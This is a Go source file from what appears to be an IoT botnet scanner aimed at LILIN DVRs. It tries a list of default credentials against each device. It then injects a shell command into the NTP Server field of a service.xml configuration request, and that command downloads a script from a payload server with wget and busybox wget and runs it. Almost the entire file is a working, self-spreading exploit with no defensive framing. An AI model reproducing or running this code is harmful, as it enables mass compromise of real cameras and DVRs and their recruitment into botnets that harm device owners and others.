package camera

import (
	"encoding/base64"
	"errors"
	"fmt"
	"net"
	"scanner/config"
	"strings"
	"sync"
	"time"
)

var paths = []string{
	"/dvr/cmd",
	"/cn/cmd",
}

func lilinCommand(target, path, credit, command string) error {
	conn, err := net.DialTimeout("tcp", target, 5*time.Second)
	if err != nil {
		return fmt.Errorf("dial error: %w", err)
	}
	defer conn.Close()

	conn.SetWriteDeadline(time.Now().Add(5 * time.Second))

	req := fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nAccept-Encoding: gzip, deflate\r\nContent-Length: %d\r\nAuthorization: Basic %s\r\nUser-Agent: Cling\r\n\r\n<?xml version=\"1.0\" encoding=\"UTF-8\"?><DVR Platform=\"Hi3520\"><SetConfiguration File=\"service.xml\"><![CDATA[<?xml version=\"1.0\" encoding=\"UTF-8\"?><DVR Platform=\"Hi3520\"><Service><NTP Enable=\"True\" Interval=\"20000\" Server=\"time.nist.gov&%s;echo DONE\"/></Service></DVR>]]></SetConfiguration></DVR>\r\n\r\n", path, target, 292+len(command), credit, command)
	_, err = conn.Write([]byte(req))
	if err != nil {
		return fmt.Errorf("write error: %w", err)
	}

	buf := make([]byte, 450)
	_, err = conn.Read(buf)
	if err != nil {
		return fmt.Errorf("read error: %w", err)
	}

	if strings.Contains(string(buf), "HTTP/1.1 200") || strings.Contains(string(buf), "HTTP/1.0 200") {
		return nil
	}

	return errors.New("failed exploitd")
}

func tryLillinAuth(target, credit string) error {
	conn, err := net.DialTimeout("tcp", target, 5*time.Second)
	if err != nil {
		return fmt.Errorf("dial error: %w", err)
	}
	defer conn.Close()

	conn.SetWriteDeadline(time.Now().Add(5 * time.Second))
	req := fmt.Sprintf("GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:76.0) Gecko/20100101 Firefox/76.0\r\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8\r\nAccept-Language: en-GB,en;q=0.5\r\nAccept-Encoding: gzip, deflate\r\nConnection: close\r\nUpgrade-Insecure-Requests: 1\r\nAuthorization: Basic %s\r\n\r\n", target, credit)
	_, err = conn.Write([]byte(req))
	if err != nil {
		return fmt.Errorf("write error: %w", err)
	}

	buf := make([]byte, 450)
	_, err = conn.Read(buf)
	if err != nil {
		return fmt.Errorf("read error: %w", err)
	}

	if strings.Contains(string(buf), "HTTP/1.1 200") || strings.Contains(string(buf), "HTTP/1.0 200") {
		return nil
	}

	return fmt.Errorf("failed auth")
}

func NewLilin(wg *sync.WaitGroup, target string) {
	defer wg.Done()
	fmt.Printf("[+] found lilin dvr: %s\n", target)

	var credits []string
	for _, credit := range config.Credits {
		credits = append(credits, base64.StdEncoding.EncodeToString([]byte(credit)))
	}

	for _, credit := range credits {
		err := tryLillinAuth(target, credit)
		if err != nil {
			continue
		}

		command := fmt.Sprintf("cd /tmp;rm -rf %s; wget http://%s/%s; busybox wget http://%s/%s;sh %s lilin;", config.Script, config.PayloadServer, config.Script, config.PayloadServer, config.Script, config.Script)
		for _, path := range paths {
			err = lilinCommand(target, path, credit, command)
			if err != nil {
				continue
			}

			fmt.Printf("[*] exploited lilin dvr: %s\n", target)
			return
		}
	}
}
